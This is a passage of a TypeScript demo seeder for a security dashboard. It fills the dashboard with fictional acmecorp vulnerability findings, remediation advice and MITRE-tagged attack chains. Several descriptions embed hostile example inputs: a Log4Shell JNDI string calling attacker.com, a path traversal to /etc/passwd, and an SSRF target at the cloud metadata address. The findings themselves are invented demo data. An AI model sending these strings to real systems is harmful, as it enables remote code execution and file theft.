/**
 * DEMO MODE DATA SEEDER
 * Populates the database with realistic, internally consistent cybersecurity demo data.
 * Isolated behind DEMO_MODE flag — safe to disable for production.
 * Idempotent: checks for existing demo data before inserting.
 */

import { db } from "./db";
import { storage } from "./storage";
import {
  scansTable,
  vulnerabilitiesTable,
  shadowFindingsTable,
  securityLogsTable,
  patchesTable,
  complianceReportsTable,
  reportsTable,
  aiRedTeamScansTable,
  aiChaosEngineTable,
  shadowCloneTable,
  honeypotEventsTable,
  interdictionLogsTable,
  ashLogsTable,
  mtdLogsTable,
} from "../shared/schema";
import { eq } from "drizzle-orm";
import { randomUUID } from "crypto";

const DEMO_TAG = "demo-seeded-v2";

// ─── Deterministic Demo IDs ──────────────────────────────────────────────────

const DEMO_USER_ID = "demo-admin-user";
const DEMO_SCAN_IDS = {
  completed: Array.from(
    { length: 25 },
    (_, i) => `demo-scan-completed-${String(i + 1).padStart(3, "0")}`,
  ),
  active: Array.from(
    { length: 12 },
    (_, i) => `demo-scan-active-${String(i + 1).padStart(3, "0")}`,
  ),
};

// ─── Realistic Enterprise Targets ────────────────────────────────────────────

const TARGETS = [
  "api.acmecorp.internal",
  "auth.acmecorp.internal",
  "payments.acmecorp.com",
  "admin.acmecorp.com",
  "staging.acmecorp.io",
  "cdn.acmecorp.net",
  "db-primary.acmecorp.internal",
  "vpn.acmecorp.com",
  "erp.acmecorp.internal",
  "mail.acmecorp.com",
  "dev-portal.acmecorp.io",
  "iot-hub.acmecorp.internal",
  "ci.acmecorp.io",
  "k8s-master.acmecorp.internal",
  "s3.acmecorp-backup.com",
  "sso.acmecorp.com",
  "monitoring.acmecorp.internal",
  "mobile-api.acmecorp.com",
  "legacy-app.acmecorp.internal",
  "finance.acmecorp.com",
  "hr-portal.acmecorp.internal",
  "partner-api.acmecorp.io",
  "sandbox.acmecorp.dev",
  "waf.acmecorp.com",
  "reporting.acmecorp.internal",
];

const ACTIVE_TARGETS = [
  "supply-chain.acmecorp.com",
  "aws-ec2-prod-01.acmecorp.com",
  "azure-k8s-cluster.acmecorp.io",
  "gcp-bigquery.acmecorp.io",
  "redis-cluster.acmecorp.internal",
  "kafka-broker.acmecorp.internal",
  "nginx-lb-01.acmecorp.com",
  "elasticsearch.acmecorp.internal",
  "grafana.acmecorp.io",
  "jenkins-master.acmecorp.internal",
  "vault.acmecorp.internal",
  "consul.acmecorp.internal",
];

const SCAN_TYPES = [
  "full",
  "quick",
  "ultimate",
  "stealth",
  "web",
  "api",
  "network",
  "cloud",
];

// ─── Vulnerability Dataset ────────────────────────────────────────────────────

interface VulnTemplate {
  title: string;
  severity: string;
  description: string;
  remediation: string;
  vector: string;
  impact: string;
  financialLoss: number;
  legalClause: string;
  blueResponse: string;
}

const VULN_TEMPLATES: VulnTemplate[] = [
  {
    title: "SQL Injection in Authentication Endpoint",
    severity: "critical",
    description:
      "The /api/auth/login endpoint is vulnerable to blind SQL injection via the `username` parameter. An unauthenticated attacker can bypass authentication, enumerate database tables, and extract sensitive user credentials including password hashes.",
    remediation:
      "Parameterize all database queries using prepared statements. Implement an ORM with strict input validation. Add WAF rules to detect and block SQL injection patterns.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
    impact:
      "Complete authentication bypass. Full database read/write access. Lateral movement to backend systems.",
    financialLoss: 2400000,
    legalClause:
      "GDPR Article 32 — Security of processing; PCI-DSS Requirement 6.3.1",
    blueResponse:
      "WAF rule deployed to block SQL metacharacters. Parameterized query migration in progress. Incident ticket SOC-2024-0891 opened.",
  },
  {
    title: "Remote Code Execution via Deserialization",
    severity: "critical",
    description:
      "The Java object deserialization endpoint at /api/data/import accepts untrusted serialized objects. Using a crafted gadget chain (Apache Commons Collections), an attacker can achieve unauthenticated remote code execution on the application server.",
    remediation:
      "Disable Java serialization for untrusted data. Implement an allowlist-based ObjectInputStream. Migrate to JSON/Protobuf for data interchange. Apply SerialKiller deserialization filter.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
    impact:
      "Unauthenticated RCE. Full server compromise. Potential supply chain attack vector.",
    financialLoss: 3800000,
    legalClause: "ISO 27001 A.14.2.5 — Secure system engineering principles",
    blueResponse:
      "Endpoint temporarily disabled. Emergency patch being prepared. Network segmentation applied to isolate affected service.",
  },
  {
    title: "Hardcoded AWS Access Key in Source Code",
    severity: "critical",
    description:
      "AWS access key AKIA4EXAMPLEKEY7890 and secret key were found hardcoded in the repository at src/services/storage.js (line 142). This key has S3:PutObject and EC2:* permissions on the production account.",
    remediation:
      "Immediately rotate all exposed credentials. Remove secrets from source code. Implement secrets management using AWS Secrets Manager or HashiCorp Vault. Add pre-commit hooks using git-secrets or truffleHog.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
    impact:
      "Full AWS S3 access. EC2 instance provisioning. Potential cryptomining, data exfiltration, or ransomware deployment on cloud infrastructure.",
    financialLoss: 890000,
    legalClause: "GDPR Article 25 — Data protection by design; SOC 2 CC6.7",
    blueResponse:
      "Credential rotated immediately. CloudTrail audit in progress. GuardDuty alert triggered. Secret moved to AWS Secrets Manager.",
  },
  {
    title: "Stored Cross-Site Scripting in User Profile",
    severity: "high",
    description:
      "The `bio` field in user profiles does not sanitize HTML input, allowing injection of arbitrary JavaScript. Attackers can steal session cookies, perform CSRF attacks, or redirect users to phishing pages. Affects all users viewing attacker profiles.",
    remediation:
      "Implement DOMPurify for client-side sanitization. Add server-side HTML encoding using OWASP Java Encoder or equivalent. Set Content-Security-Policy headers to restrict script sources.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N",
    impact:
      "Session hijacking. Account takeover for all users who view attacker profile. Malware distribution via crafted payloads.",
    financialLoss: 450000,
    legalClause:
      "GDPR Article 32 — Security of processing; OWASP Top 10 A03:2021",
    blueResponse:
      "CSP header enforced. Input sanitization deployed in v2.3.1 hotfix. Existing stored payloads purged from database.",
  },
  {
    title: "Insecure Direct Object Reference — Invoice Access",
    severity: "high",
    description:
      "The /api/invoices/:id endpoint does not verify that the authenticated user owns the requested invoice. By incrementing the integer invoice ID, any authenticated user can access invoices belonging to other customers.",
    remediation:
      "Implement server-side authorization checks for every resource access. Use UUIDs instead of sequential integer IDs. Add row-level security policies in the database.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    impact:
      "Full access to all customer invoices, payment details, and financial records. GDPR data breach notification required.",
    financialLoss: 320000,
    legalClause:
      "GDPR Article 5(1)(f) — Integrity and confidentiality; PCI-DSS Requirement 7",
    blueResponse:
      "Authorization middleware deployed. Retrospective audit of access logs identifies 847 unauthorized accesses. GDPR DPA notification prepared.",
  },
  {
    title: "XML External Entity (XXE) Injection",
    severity: "high",
    description:
      "The /api/import/xml endpoint processes XML without disabling external entity processing. An attacker can use XXE to read arbitrary server files (/etc/passwd, application configs), perform SSRF attacks, and potentially achieve denial of service.",
    remediation:
      "Disable DOCTYPE declarations and external entity processing in all XML parsers. Use JAXP with secure processing features enabled. Prefer JSON over XML for data exchange.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:L",
    impact:
      "Local file disclosure including SSH keys and database credentials. SSRF to internal services. Potential cloud metadata service access.",
    financialLoss: 280000,
    legalClause: "ISO 27001 A.14.1.2 — Securing application services",
    blueResponse:
      "XML parser hardened. DTD processing disabled globally. Internal IP ranges blocked at WAF.",
  },
  {
    title: "JWT Algorithm Confusion Attack",
    severity: "high",
    description:
      "The API accepts JWTs signed with either RS256 or HS256, and the algorithm is read from the token header without validation. An attacker can forge tokens by signing them with HS256 using the public key as the HMAC secret.",
    remediation:
      "Pin the expected algorithm server-side. Never accept the algorithm from the token header. Use a dedicated JWT library with algorithm allowlisting.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    impact:
      "Full authentication bypass. Ability to impersonate any user including administrators.",
    financialLoss: 560000,
    legalClause:
      "SOC 2 CC6.1 — Logical and physical access controls; ISO 27001 A.9.4.2",
    blueResponse:
      "Algorithm pinned to RS256. All issued tokens invalidated. Emergency key rotation completed.",
  },
  {
    title: "Server-Side Request Forgery (SSRF) via Webhook",
    severity: "high",
    description:
      "The webhook configuration endpoint at /api/webhooks does not validate the target URL. Attackers can point webhooks to internal services, including the AWS metadata service (169.254.169.254), gaining access to IAM credentials.",
    remediation:
      "Implement a strict URL allowlist for webhook destinations. Block RFC-1918 and link-local IP ranges. Add DNS rebinding protections. Use a dedicated egress proxy for outbound requests.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N",
    impact:
      "AWS IMDSv1 credential theft. Access to internal APIs behind the firewall. Potential lateral movement to production databases.",
    financialLoss: 670000,
    legalClause:
      "CIS Control 9 — Email and Web Browser Protections; OWASP Top 10 A10:2021",
    blueResponse:
      "IMDSv2 enforced on all EC2 instances. Webhook URL validation deployed. SSRF detection rules added to WAF.",
  },
  {
    title: "Broken Access Control — Admin Panel Exposed",
    severity: "high",
    description:
      "The administrative panel at /admin is protected only by client-side JavaScript redirects. Any authenticated user who directly navigates to the endpoint gains full administrative access without server-side authorization checks.",
    remediation:
      "Implement server-side role-based access control (RBAC). Validate admin permissions on every API endpoint. Never rely on client-side redirects for security.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L",
    impact:
      "Any authenticated user can access admin functions: user management, billing, system configuration, and data exports.",
    financialLoss: 410000,
    legalClause:
      "OWASP Top 10 A01:2021 — Broken Access Control; GDPR Article 32",
    blueResponse:
      "Server-side admin middleware deployed. Privilege escalation incident investigated. Audit of all admin actions since deployment initiated.",
  },
  {
    title: "Sensitive Data Exposure — PII in API Response",
    severity: "medium",
    description:
      "The /api/users endpoint returns full user objects including password_hash, SSN, date_of_birth, and credit card last 4 digits. These fields are not required by the client and represent unnecessary data exposure.",
    remediation:
      "Implement response filtering using DTOs or projection queries. Never return password hashes or sensitive PII in API responses. Apply the principle of data minimization.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    impact:
      "Exposure of PII to unauthorized parties. GDPR data minimization violation. Risk of credential stuffing using exposed password hashes.",
    financialLoss: 185000,
    legalClause:
      "GDPR Article 5(1)(c) — Data minimization; CCPA Section 1798.150",
    blueResponse:
      "API response filtering applied. PII fields masked. DPA notification assessment underway.",
  },
  {
    title: "Unpatched Log4j (Log4Shell) — CVE-2021-44228",
    severity: "critical",
    description:
      "Log4j version 2.14.1 detected in the Java application stack. The JNDI lookup feature is enabled, allowing an attacker to achieve RCE by logging a crafted string such as ${jndi:ldap://attacker.com/exploit}.",
    remediation:
      "Upgrade Log4j to 2.17.1 or later. If immediate upgrade is not possible, set log4j2.formatMsgNoLookups=true. Block outbound LDAP/RMI traffic at the firewall.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H — CVSS 10.0",
    impact:
      "Unauthenticated RCE on any system running the affected Log4j version. Complete system compromise.",
    financialLoss: 4200000,
    legalClause:
      "CISA Emergency Directive 22-02; ISO 27001 A.12.6.1 — Management of technical vulnerabilities",
    blueResponse:
      "Emergency Log4j upgrade completed. All User-Agent and input fields sanitized. Retrospective log analysis for exploitation indicators running.",
  },
  {
    title: "Insecure Cryptographic Storage — MD5 Password Hashing",
    severity: "high",
    description:
      "User passwords are hashed using MD5 without salting. MD5 is a broken hashing algorithm vulnerable to rainbow table and brute-force attacks. A database breach would expose all user passwords within hours.",
    remediation:
      "Migrate to bcrypt, scrypt, or Argon2 with appropriate work factors. Implement password re-hashing on next login for existing users. Force password resets for high-privilege accounts.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    impact:
      "Rapid decryption of all user passwords following any database breach. Credential stuffing attacks on other services.",
    financialLoss: 760000,
    legalClause: "GDPR Article 32(1)(a) — Encryption; NIST SP 800-63B",
    blueResponse:
      "bcrypt migration script deployed. Force password reset for all users scheduled. Existing MD5 hashes invalidated.",
  },
  {
    title: "Missing Rate Limiting on OTP Endpoint",
    severity: "medium",
    description:
      "The /api/auth/verify-otp endpoint has no rate limiting. An attacker can brute-force a 6-digit OTP in under 17 minutes by sending 1,000,000 requests, bypassing multi-factor authentication.",
    remediation:
      "Implement account lockout after 5 failed OTP attempts. Add exponential backoff between attempts. Use time-based OTPs (TOTP) with short validity windows. Add CAPTCHA for repeated failures.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    impact:
      "MFA bypass for any account. Full account takeover without knowledge of backup codes.",
    financialLoss: 220000,
    legalClause:
      "NIST SP 800-63B Section 5.2.2 — Replay resistance; ISO 27001 A.9.4.2",
    blueResponse:
      "Rate limiting enforced: 5 attempts per 15-minute window. Account lockout deployed. Suspicious IP ranges temporarily blocked.",
  },
  {
    title: "Path Traversal in File Download Endpoint",
    severity: "high",
    description:
      "The /api/files/download?name= parameter does not sanitize directory traversal sequences. Using ../../../etc/passwd, an attacker can read arbitrary files from the server filesystem including SSH private keys and application configuration.",
    remediation:
      "Canonicalize file paths before access. Validate that the resolved path stays within the designated file directory using Path.normalize(). Serve files from a dedicated storage bucket rather than the filesystem.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    impact:
      "Arbitrary file read. Disclosure of SSH keys, TLS certificates, database passwords, and application secrets.",
    financialLoss: 340000,
    legalClause:
      "OWASP Top 10 A01:2021; CWE-22 — Improper Limitation of a Pathname",
    blueResponse:
      "Path validation deployed. Directory traversal attempts blocked. Server private keys rotated as precaution.",
  },
  {
    title: "Open Redirect in OAuth Callback",
    severity: "medium",
    description:
      "The OAuth 2.0 callback endpoint at /auth/callback?redirect_uri= accepts arbitrary redirect targets without validation against a registered URI allowlist. This enables phishing attacks using trusted domain reputation.",
    remediation:
      "Validate redirect_uri against a strict allowlist of registered URIs. Never perform string prefix matching. Implement state parameter validation to prevent CSRF in OAuth flows.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
    impact:
      "Phishing attacks using trusted company domain. OAuth token theft. User credential harvesting.",
    financialLoss: 95000,
    legalClause:
      "OAuth 2.0 Security Best Practices RFC 9700; OWASP Testing Guide OTG-CLIENT-004",
    blueResponse:
      "redirect_uri allowlist enforced. Malicious redirect attempts logged. Phishing incident report filed.",
  },
  {
    title: "Kubernetes API Server Exposed to Internet",
    severity: "critical",
    description:
      "The Kubernetes API server is accessible on port 6443 from the public internet. Anonymous authentication is enabled, allowing enumeration of cluster resources. Combined with a misconfigured ClusterRole, this leads to full cluster compromise.",
    remediation:
      "Restrict API server access to VPN IP ranges. Disable anonymous authentication. Implement network policies. Use a dedicated bastion host for cluster management access.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
    impact:
      "Complete Kubernetes cluster compromise. Container escape to underlying nodes. Access to all deployed application secrets and database credentials.",
    financialLoss: 5100000,
    legalClause:
      "CIS Kubernetes Benchmark v1.7; ISO 27001 A.13.1.1 — Network controls",
    blueResponse:
      "API server firewall rule updated immediately. Anonymous auth disabled. RBAC audit initiated. All service account tokens rotated.",
  },
  {
    title: "Subdomain Takeover — Dangling CNAME",
    severity: "high",
    description:
      "The subdomain careers.acmecorp.com has a CNAME record pointing to acmecorp.careers.io, which is an expired third-party service account. An attacker can register this account and serve malicious content under the company domain.",
    remediation:
      "Remove dangling DNS records immediately. Implement a DNS change management process. Regularly scan for and audit CNAME records pointing to external services.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:H/A:N",
    impact:
      "Phishing using official subdomain. Cookie theft exploiting parent domain cookie scope. Credential harvesting at scale.",
    financialLoss: 275000,
    legalClause:
      "GDPR Article 5 — Principles; Brand protection and reputational damage",
    blueResponse:
      "Dangling CNAME removed. Subdomain monitoring added to continuous scan schedule. DNS change control process implemented.",
  },
  {
    title: "Insecure Deserialization in Session Cookie",
    severity: "critical",
    description:
      "The application uses Python pickle serialization for session cookies stored client-side. Since there is no HMAC signature validation, an attacker can craft a malicious pickle payload to achieve remote code execution when the cookie is deserialized.",
    remediation:
      "Never deserialize untrusted data using pickle. Use server-side session storage with signed session IDs. Migrate to JWT with RS256 or use a session store (Redis).",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
    impact:
      "Unauthenticated RCE via crafted cookie. Complete server takeover without any credentials.",
    financialLoss: 3200000,
    legalClause:
      "OWASP Top 10 A08:2021 — Software and Data Integrity Failures; CWE-502",
    blueResponse:
      "Session serialization migrated to server-side Redis store. All existing sessions invalidated. Users forced to re-authenticate.",
  },
  {
    title: "HTTP Security Headers Missing",
    severity: "low",
    description:
      "Multiple HTTP security headers are absent from API responses: X-Frame-Options, X-Content-Type-Options, HSTS, Referrer-Policy, and Content-Security-Policy. This exposes the application to clickjacking, MIME sniffing, and downgrade attacks.",
    remediation:
      "Configure security headers using helmet.js or equivalent middleware. Implement a strict CSP policy. Enable HSTS with a minimum max-age of 31536000 (1 year) and includeSubDomains.",
    vector: "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:L/I:L/A:N",
    impact:
      "Clickjacking attacks. MIME-type confusion exploits. Protocol downgrade to HTTP exposing session tokens.",
    financialLoss: 45000,
    legalClause: "OWASP Security Headers Project; CIS Control 9",
    blueResponse:
      "Helmet.js middleware deployed. CSP policy drafted and tested. HSTS enabled with 1-year max-age.",
  },
  {
    title: "Exposed .git Directory on Production Server",
    severity: "high",
    description:
      "The .git directory is accessible at https://payments.acmecorp.com/.git/config. This allows an attacker to reconstruct the entire source code, extract hardcoded secrets, discover internal API endpoints, and understand the application architecture.",
    remediation:
      "Block web server access to .git directory via server configuration. Never deploy applications by cloning repositories to public document roots. Use CI/CD pipelines to build and deploy artifacts.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
    impact:
      "Full source code disclosure. Extraction of hardcoded database passwords, API keys, and internal hostnames.",
    financialLoss: 520000,
    legalClause:
      "ISO 27001 A.14.3.1 — Protection of test data; GDPR Article 25",
    blueResponse:
      ".git directory blocked at nginx level. Source code audit for hardcoded secrets initiated. CI/CD pipeline deployment enforced.",
  },
  {
    title: "Privilege Escalation via Mass Assignment",
    severity: "high",
    description:
      "The user update API at PUT /api/users/:id passes the entire request body to the ORM without field filtering. An attacker can set isAdmin: true in the request body to elevate their own privileges to administrator.",
    remediation:
      "Implement an explicit allowlist of user-updateable fields. Never pass request body directly to ORM update methods. Use dedicated DTOs for each endpoint.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
    impact:
      "Any authenticated user can grant themselves administrator privileges. Full platform takeover.",
    financialLoss: 890000,
    legalClause: "OWASP Top 10 A01:2021; GDPR Article 32",
    blueResponse:
      "Field allowlist implemented. Privilege escalation audit completed. Suspicious admin accounts investigated.",
  },
  {
    title: "Unencrypted Database Connection",
    severity: "medium",
    description:
      "The application connects to PostgreSQL without SSL/TLS enabled (ssl: false in connection config). Network traffic between the application server and database is transmitted in plaintext, exploitable via ARP spoofing or rogue access points on the internal network.",
    remediation:
      "Enable SSL/TLS for all database connections. Configure PostgreSQL to require SSL (ssl=require in connection string). Implement certificate-based authentication for database access.",
    vector: "CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N",
    impact:
      "Database credential theft. Full database content disclosure including PII and financial data. Query injection via MITM.",
    financialLoss: 310000,
    legalClause:
      "PCI-DSS Requirement 4.2.1 — Encrypt transmission of cardholder data; GDPR Article 32(1)(a)",
    blueResponse:
      "Database SSL enforced. Certificate rotation completed. Network monitoring deployed on database subnet.",
  },
  {
    title: "Dependency Confusion Attack Vector",
    severity: "medium",
    description:
      "Internal npm packages are published to the private registry without being registered on the public npmjs.com registry. An attacker can publish malicious packages with the same names at higher version numbers, causing developers to unknowingly pull malicious code.",
    remediation:
      "Register all internal package names on the public registry (as empty scoped packages). Configure npm to always prefer the private registry using scoped packages. Implement package integrity verification in CI/CD.",
    vector: "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:H/A:H",
    impact:
      "Supply chain compromise. Malicious code execution in developer environments and CI/CD pipelines. Potential production deployment of backdoored packages.",
    financialLoss: 1200000,
    legalClause: "SLSA Framework Level 2 — Build integrity; NIST SP 800-218",
    blueResponse:
      "Internal packages scoped and registered publicly. npm config updated. CI/CD pipeline now verifies package checksums against internal registry.",
  },
  {
    title: "Reflected XSS via URL Fragment",
    severity: "medium",
    description:
      "The error page renders the URL fragment (#) into the DOM via document.write() without encoding. Attackers can craft URLs containing JavaScript payloads in the fragment identifier that execute in the victim's browser when they follow a phishing link.",
    remediation:
      "Never use document.write() with URL-derived content. Use textContent instead of innerHTML. Apply output encoding for all DOM insertion operations. Implement a strict CSP to prevent inline script execution.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
    impact:
      "Session hijacking. Credential theft via fake login forms. Malware distribution using company brand.",
    financialLoss: 130000,
    legalClause: "OWASP Top 10 A03:2021 — Injection; CWE-79",
    blueResponse:
      "document.write() removed from error page. DOMPurify applied. CSP updated to block inline scripts.",
  },
  {
    title: "Verbose Error Messages in Production",
    severity: "low",
    description:
      "Unhandled exceptions return full stack traces including file paths, database query details, ORM version, and internal service hostnames in API error responses. This intelligence significantly accelerates attacker reconnaissance.",
    remediation:
      "Implement generic error messages in production. Log detailed errors server-side only. Create an error handling middleware that strips sensitive information before sending responses. Set NODE_ENV=production.",
    vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
    impact:
      "Accelerated attack reconnaissance. Disclosure of internal technology stack, file system structure, and database schema details.",
    financialLoss: 25000,
    legalClause: "OWASP Top 10 A05:2021 — Security Misconfiguration; CWE-209",
    blueResponse:
      "Production error handling middleware deployed. Stack traces removed from responses. Detailed logs redirected to centralized logging system.",
  },
  // Additional vulns to reach 70
  ...Array.from({ length: 45 }, (_, i) => generateAdditionalVuln(i)),
];

function generateAdditionalVuln(index: number): VulnTemplate {
  const additionalVulns: VulnTemplate[] = [
    {
      title: "CSRF Token Not Validated on State-Changing Endpoints",
      severity: "medium",
      description:
        "Multiple POST endpoints that perform state-changing operations do not validate CSRF tokens. An attacker can craft a malicious page that silently performs actions on behalf of authenticated users.",
      remediation:
        "Implement CSRF token validation using double-submit cookie pattern or synchronizer tokens. Use SameSite=Strict cookie attribute. Verify Origin/Referer headers as secondary defense.",
      vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N",
      impact:
        "Unauthorized state changes on behalf of authenticated users. Account modifications, fund transfers, data deletion.",
      financialLoss: 175000,
      legalClause: "OWASP Top 10 A01:2021; GDPR Article 32",
      blueResponse:
        "CSRF tokens deployed across all state-changing endpoints. SameSite cookie attribute enforced.",
    },
    {
      title: "Weak Password Policy Enforcement",
      severity: "low",
      description:
        "The application accepts passwords as short as 6 characters with no complexity requirements. Users can set common passwords like 'password123' or 'admin'. No password breach checking is implemented.",
      remediation:
        "Enforce minimum 12-character passwords with complexity. Integrate HaveIBeenPwned API to reject breached passwords. Implement password strength meter in UI.",
      vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N",
      impact:
        "Credential stuffing attacks. Brute force account takeover. Widespread account compromise via common password dictionaries.",
      financialLoss: 85000,
      legalClause: "NIST SP 800-63B; CIS Control 5.2",
      blueResponse:
        "Password policy updated. Users prompted to reset weak passwords. HaveIBeenPwned integration deployed.",
    },
    {
      title: "TLS 1.0/1.1 Protocols Enabled",
      severity: "medium",
      description:
        "The web server still supports deprecated TLS 1.0 and TLS 1.1 protocols, which have known cryptographic weaknesses including POODLE and BEAST attacks.",
      remediation:
        "Disable TLS 1.0 and TLS 1.1 in server configuration. Enforce TLS 1.2 minimum with TLS 1.3 preferred. Update cipher suites to exclude NULL, RC4, DES, and 3DES.",
      vector: "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N",
      impact:
        "Man-in-the-middle attacks on users with older browsers. Session token decryption. Credential theft.",
      financialLoss: 140000,
      legalClause: "PCI-DSS Requirement 4.2.1; NIST SP 800-52 Rev 2",
      blueResponse:
        "TLS 1.0/1.1 disabled on all load balancers. TLS 1.3 enabled. Legacy client compatibility assessment completed.",
    },
    {
      title: "Unvalidated File Upload — Server-Side Script Upload",
      severity: "critical",
      description:
        "The file upload endpoint only validates file extensions client-side. By modifying the Content-Type header, attackers can upload PHP or JSP webshells that execute when accessed via the upload directory.",
      remediation:
        "Validate file content using magic bytes on the server. Store uploads outside the web root or in isolated object storage. Execute content through a sanitization pipeline before storage.",
      vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H",
      impact:
        "Webshell upload leading to RCE. Full server compromise. Access to application secrets and database credentials.",
      financialLoss: 2800000,
      legalClause: "OWASP Top 10 A04:2021 — Insecure Design; CWE-434",
      blueResponse:
        "File upload moved to isolated S3 bucket. Content-type validation enforced server-side. Upload directory made non-executable.",
    },
    {
      title: "Debug Endpoint Exposed in Production",
      severity: "high",
      description:
        "The /_debug/pprof and /debug/vars endpoints are accessible in production, exposing memory heap dumps, goroutine stacks, and application runtime metrics including environment variables.",
      remediation:
        "Disable all debug endpoints in production builds. Use feature flags tied to NODE_ENV. Restrict any monitoring endpoints to internal network ranges only.",
      vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
      impact:
        "Memory dump reveals encryption keys, session tokens, and database credentials held in application memory.",
      financialLoss: 460000,
      legalClause: "OWASP Top 10 A05:2021 — Security Misconfiguration; CWE-215",
      blueResponse:
        "Debug endpoints disabled and removed from production build. Firewall rules updated. Memory contents audited.",
    },
  ];

  const vuln = additionalVulns[index % additionalVulns.length];
  return {
    ...vuln,
    title: `${vuln.title} [${index + 1}]`,
    financialLoss: vuln.financialLoss + index * 12500,
  };
}

// ─── Attack Chains ─────────────────────────────────────────────────────────────

const ATTACK_CHAIN_TEMPLATES = [
  {
    name: "Supply Chain Compromise → Lateral Movement → Data Exfiltration",
    stage: "Initial Access → Execution → Collection → Exfiltration",
    mitreIds: ["T1195.002", "T1059.001", "T1083", "T1041"],
    confidence: 97,
    exploitability: "High",
  },
  {
    name: "Phishing → Credential Theft → Privilege Escalation → Ransomware",
    stage: "Initial Access → Credential Access → Privilege Escalation → Impact",
    mitreIds: ["T1566.001", "T1056.001", "T1548.002", "T1486"],
    confidence: 89,
    exploitability: "High",
  },
  {
    name: "SQL Injection → Database Dump → PII Exfiltration",
    stage: "Initial Access → Discovery → Collection → Exfiltration",
    mitreIds: ["T1190", "T1213", "T1048.003"],
    confidence: 99,
    exploitability: "Critical",
  },
  {
    name: "Exposed Admin Panel → Webshell Upload → C2 Beaconing",
    stage: "Exploitation → Persistence → Command and Control",
    mitreIds: ["T1078.003", "T1505.003", "T1071.001"],
    confidence: 94,
    exploitability: "High",
  },
  {
    name: "K8s API Exposure → Container Escape → Node Compromise",
    stage: "Discovery → Privilege Escalation → Defense Evasion",
    mitreIds: ["T1613", "T1611", "T1562.001"],
    confidence: 91,
    exploitability: "Critical",
  },
  {
    name: "Subdomain Takeover → Cookie Theft → Session Hijacking",
    stage: "Reconnaissance → Collection → Credential Access",
    mitreIds: ["T1583.001", "T1539", "T1078.001"],
    confidence: 85,
    exploitability: "Medium",
  },
  {
    name: "SSRF → AWS Metadata → IAM Privilege Escalation",
    stage: "Exploitation → Discovery → Privilege Escalation",
    mitreIds: ["T1090", "T1552.005", "T1098"],
    confidence: 96,
    exploitability: "Critical",
  },
  {
    name: "Weak Password → Account Takeover → Insider Data Theft",
    stage: "Credential Access → Initial Access → Exfiltration",
    mitreIds: ["T1110.001", "T1078", "T1030"],
    confidence: 78,
    exploitability: "Medium",
  },
  {
    name: "XXE → SSRF → Internal Service Discovery",
    stage: "Exploitation → Discovery",
    mitreIds: ["T1190", "T1090.003", "T1016"],
    confidence: 88,
    exploitability: "High",
  },
  {
    name: "Deserialization RCE → Persistence → Rootkit Installation",
    stage: "Execution → Persistence → Defense Evasion",
    mitreIds: ["T1059", "T1547", "T1014"],
    confidence: 95,
    exploitability: "Critical",
  },
  {
    name: "JWT Forgery → Admin Impersonation → Bulk Data Export",
    stage: "Credential Access → Privilege Escalation → Exfiltration",
    mitreIds: ["T1134.005", "T1078.003", "T1020"],
    confidence: 93,
    exploitability: "High",
  },
  {
    name: "Log4Shell → Reverse Shell → Cryptominer Deployment",
    stage: "Initial Access → Execution → Impact",
    mitreIds: ["T1190", "T1059.004", "T1496"],
    confidence: 99,
    exploitability: "Critical",
  },
  {
    name: "IDOR → Financial Record Access → Regulatory Breach",
    stage: "Broken Access Control → Data Exposure",
    mitreIds: ["T1212", "T1213.002"],
    confidence: 82,
    exploitability: "High",
  },
  {
    name: "DOM XSS → BeEF Hook → Browser Exploitation",
    stage: "Initial Access → Execution → Collection",
    mitreIds: ["T1059.007", "T1185", "T1113"],
    confidence: 76,
    exploitability: "Medium",
  },
  {
    name: "Git Exposure → Secret Extraction → Cloud Account Takeover",
    stage: "Reconnaissance → Credential Access → Impact",
    mitreIds: ["T1592.003", "T1552.001", "T1078.004"],
    confidence: 100,
    exploitability: "Critical",
  },
];

